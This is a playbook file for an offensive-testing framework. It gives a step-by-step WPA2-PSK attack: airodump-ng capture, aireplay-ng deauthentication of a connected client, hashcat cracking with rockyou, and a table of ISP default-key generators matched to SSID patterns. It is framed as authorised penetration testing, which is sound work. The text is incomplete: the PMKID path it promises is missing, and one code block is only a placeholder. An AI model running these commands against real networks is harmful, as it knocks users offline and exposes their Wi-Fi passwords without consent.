---
name: "WPA2-PSK handshake / PMKID"
description: "WPA/WPA2-PSK handshake capture via targeted deauth + PMKID (no deauth required) + offline hashcat cracking. The most common consumer/SMB encryption mode in 2026."
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# WPA2-PSK handshake / PMKID

## Prerequisites

- Monitor-mode-capable adapter on the Wi-Fi channel of the target
  BSSID. Set via `airmon-ng start <iface>`.
- Tools installed: `aircrack-ng` suite, `hcxdumptool`,
  `hcxpcapngtool`, `hashcat`. All in the standard Kali image; on
  the dropbox mode confirm with `which hcxdumptool`.

## Path B: four-way handshake (needs a client + deauth)

```bash
# 1. Start the capture.
sudo airodump-ng --bssid <BSSID> -c <CHANNEL> -w /tmp/cap <mon-iface>

# 2. In a separate session, send a SINGLE targeted deauth to a
#    connected client (NOT broadcast - broadcast deauth is loud
#    and only legal on the engagement's `permitted_actions`).
sudo aireplay-ng --deauth 1 -a <BSSID> -c <CLIENT_MAC> <mon-iface>

# 3. Confirm WPA handshake in airodump's header line.
# 4. Stop, convert, crack.
hcxpcapngtool -o /tmp/handshake.hc22000 /tmp/cap-01.cap
hashcat -m 22000 /tmp/handshake.hc22000 /usr/share/wordlists/rockyou.txt
```

## Vendor PSK generators

Some ISPs ship APs with a deterministic PSK derived from the BSSID
or SSID. Try the matching generator BEFORE rockyou:

| Vendor   | Pattern                         | Generator |
|----------|---------------------------------|-----------|
| UPC      | `UPCxxxxxxxx` SSID              | upc-keys / upc-wifi |
| Sky      | `Skyxxxxx`                      | sky-keys / SkyChecker |
| BT       | `BTHub5-xxxx`                   | bt-default-keygen |
| TalkTalk | `TalkTalkxxxxxx`                | talktalk-keygen |

If the SSID matches a known vendor default pattern, the PSK is in
the top 100k attempts of the matching generator. Skip rockyou.

## Evidence

Persist the captured handshake / PMKID to
`./evidence/wireless/<bssid>.hc22000`. On crack success,
add a `Credential` node:

```python
# record this in Oddjob: add_finding or record_fact
```

## ZFP

Two-method evidence:

1. The .hc22000 file with the captured material.
2. A `hashcat --show` line proving the PSK matches the hash.

If both don't exist, the finding is "captured, not cracked" and the
deliverable distinguishes them.

## References

- `references/vendor-generators.md` — vendor PSK generator install +
  usage, where to source the rainbow tables.
- `references/wpa3-transition-mode-notes.md` — when the target is
  WPA3-Personal in transition mode, try `wpa3-sae` skill instead.
